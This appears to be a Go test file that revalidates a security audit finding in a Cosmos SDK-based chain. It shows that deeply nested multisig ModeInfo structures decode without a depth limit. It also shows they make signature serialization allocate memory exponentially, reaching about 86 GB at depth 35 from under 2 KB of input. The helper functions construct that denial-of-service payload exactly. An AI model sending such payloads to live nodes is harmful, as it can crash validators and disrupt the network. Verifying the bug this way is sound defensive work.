package app

import (
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	cryptotypes "github.com/cosmos/cosmos-sdk/crypto/types"
	txtypes "github.com/cosmos/cosmos-sdk/types/tx"
	"github.com/cosmos/cosmos-sdk/types/tx/signing"
	authtx "github.com/cosmos/cosmos-sdk/x/auth/tx"
	"github.com/stretchr/testify/require"
)

// C1 revalidation (report1-security-audit.md):
// signatureDataToBz on a unary ModeInfo_Multi nest doubles retained bytes each
// level via MultiSignature.Marshal of all descendant slices. The unexported
// ante helper is reproduced here byte-for-byte so we can measure A(d) safely.

// signatureDataToBz mirrors cosmos-sdk x/auth/ante/sigverify.go::signatureDataToBz
// (gonka-ai/cosmos-sdk@v0.53.3-ps19-observability).
func signatureDataToBz(data signing.SignatureData) ([][]byte, error) {
	if data == nil {
		return nil, fmt.Errorf("got empty SignatureData")
	}
	switch data := data.(type) {
	case *signing.SingleSignatureData:
		return [][]byte{data.Signature}, nil
	case *signing.MultiSignatureData:
		sigs := [][]byte{}
		for _, d := range data.Signatures {
			nestedSigs, err := signatureDataToBz(d)
			if err != nil {
				return nil, err
			}
			sigs = append(sigs, nestedSigs...)
		}
		multiSignature := cryptotypes.MultiSignature{Signatures: sigs}
		aggregatedSig, err := multiSignature.Marshal()
		if err != nil {
			return nil, err
		}
		sigs = append(sigs, aggregatedSig)
		return sigs, nil
	default:
		return nil, fmt.Errorf("unexpected signature data type %T", data)
	}
}

func unaryModeInfo(depth int) *txtypes.ModeInfo {
	// Leaf: Single DIRECT (any mode; decoding does not verify the signature).
	leaf := &txtypes.ModeInfo{
		Sum: &txtypes.ModeInfo_Single_{
			Single: &txtypes.ModeInfo_Single{Mode: signing.SignMode_SIGN_MODE_DIRECT},
		},
	}
	mi := leaf
	for i := 0; i < depth; i++ {
		mi = &txtypes.ModeInfo{
			Sum: &txtypes.ModeInfo_Multi_{
				Multi: &txtypes.ModeInfo_Multi{
					Bitarray:  nil, // nil bitarray still decodes
					ModeInfos: []*txtypes.ModeInfo{mi},
				},
			},
		}
	}
	return mi
}

func unaryMultiSignatureWire(depth, leafLen int) []byte {
	leaf := make([]byte, leafLen)
	if leafLen > 0 {
		leaf[0] = 0x01
	}
	sig := leaf
	for i := 0; i < depth; i++ {
		ms := cryptotypes.MultiSignature{Signatures: [][]byte{sig}}
		bz, err := ms.Marshal()
		if err != nil {
			panic(err)
		}
		sig = bz
	}
	return sig
}

func expectedAggSize(leafLen, depth int) int {
	// A(1) = Marshal([leaf]) = 1 + sov(leafLen) + leafLen
	a := 1 + sov(leafLen) + leafLen
	for d := 2; d <= depth; d++ {
		a = 2*a + 1 + sov(a)
	}
	return a
}

func sov(n int) int {
	if n < 0 {
		panic(n)
	}
	s := 1
	for n >= 0x80 {
		n >>= 7
		s++
	}
	return s
}

func TestC1_SignatureDataToBz_ExponentialGrowth(t *testing.T) {
	for _, leafLen := range []int{0, 1} {
		leafLen := leafLen
		t.Run(fmt.Sprintf("leaf=%d", leafLen), func(t *testing.T) {
			for d := 1; d <= 12; d++ {
				modeInfo := unaryModeInfo(d)
				wire := unaryMultiSignatureWire(d, leafLen)
				data, err := authtx.ModeInfoAndSigToSignatureData(modeInfo, wire)
				require.NoError(t, err, "depth %d must decode (no ModeInfo depth bound)", d)

				sigBzs, err := signatureDataToBz(data)
				require.NoError(t, err)
				require.GreaterOrEqual(t, len(sigBzs), 1)
				agg := sigBzs[len(sigBzs)-1]
				want := expectedAggSize(leafLen, d)
				require.Equal(t, want, len(agg), "depth=%d leaf=%d: aggregated MultiSignature.Marshal size", d, leafLen)
			}
		})
	}

	// Audit checkpoints (L=1 A(10)=2573; L=0 A(10)=2053 / A(12)=8221).
	require.Equal(t, 2573, expectedAggSize(1, 10))
	require.Equal(t, 2053, expectedAggSize(0, 10))
	require.Equal(t, 8221, expectedAggSize(0, 12))
	// L=1 A(12): recurrence yields 10301 (audit hand-calc said 10304; measured Marshal wins).
	require.Equal(t, 10301, expectedAggSize(1, 12))
}

func TestC1_ModeInfoAndSigToSignatureData_NoDepthBound(t *testing.T) {
	// Prove the decoder accepts nesting far past any legitimate multisig depth.
	// Stop at 20: A(20)≈2.5 MiB aggregate — safe; proves unbounded recursion.
	const depth = 20
	modeInfo := unaryModeInfo(depth)
	wire := unaryMultiSignatureWire(depth, 1)
	data, err := authtx.ModeInfoAndSigToSignatureData(modeInfo, wire)
	require.NoError(t, err)

	sigBzs, err := signatureDataToBz(data)
	require.NoError(t, err)
	agg := sigBzs[len(sigBzs)-1]
	require.Equal(t, expectedAggSize(1, depth), len(agg))
	require.Greater(t, len(agg), 1<<20, "depth 20 already >1 MiB from ~wire-sized nest")
}

func TestC1_WireBytesStayTinyWhileHeapExplodes(t *testing.T) {
	// Attacker wire size grows ~linearly with depth; heap aggregate grows ~2^d.
	type row struct {
		depth, wire, agg int
	}
	var rows []row
	for _, d := range []int{10, 12, 20, 25, 30, 35} {
		wire := unaryMultiSignatureWire(d, 1)
		modeInfo := unaryModeInfo(d)
		modeBz, err := modeInfo.Marshal()
		require.NoError(t, err)
		rows = append(rows, row{
			depth: d,
			wire:  len(wire) + len(modeBz),
			agg:   expectedAggSize(1, d),
		})
	}
	for _, r := range rows {
		t.Logf("depth=%d mode+sig wire≈%d B  A(d)=%d (%.3f GiB)",
			r.depth, r.wire, r.agg, float64(r.agg)/(1<<30))
	}
	// Depth 35: ~hundreds of bytes of ModeInfo+sig nesting → ~80 GiB / 86.4 GB one alloc.
	require.Equal(t, 86440444155, expectedAggSize(1, 35))
	require.Less(t, rows[len(rows)-1].wire, 2000, "ModeInfo+sig nest stays kilobytes-scale")
	require.Greater(t, expectedAggSize(1, 35), 80<<30)
}

func TestC1_AnteOrder_SetPubKeyBeforeSigCount(t *testing.T) {
	// Reachability on this tree: NewAnteHandler places SetPubKeyDecorator before
	// ValidateSigCount / SigGas / SigVerification. Nil PublicKey skips address
	// check but still runs GetSignaturesV2 → signatureDataToBz.
	_, thisFile, _, ok := runtime.Caller(0)
	require.True(t, ok)
	src, err := os.ReadFile(filepath.Join(filepath.Dir(thisFile), "ante.go"))
	require.NoError(t, err)
	body := string(src)
	iPub := strings.Index(body, "NewSetPubKeyDecorator")
	iCnt := strings.Index(body, "NewValidateSigCountDecorator")
	iGas := strings.Index(body, "NewSigGasConsumeDecorator")
	iVer := strings.Index(body, "NewSigVerificationDecorator")
	require.GreaterOrEqual(t, iPub, 0)
	require.Greater(t, iCnt, iPub)
	require.Greater(t, iGas, iCnt)
	require.Greater(t, iVer, iGas)
}
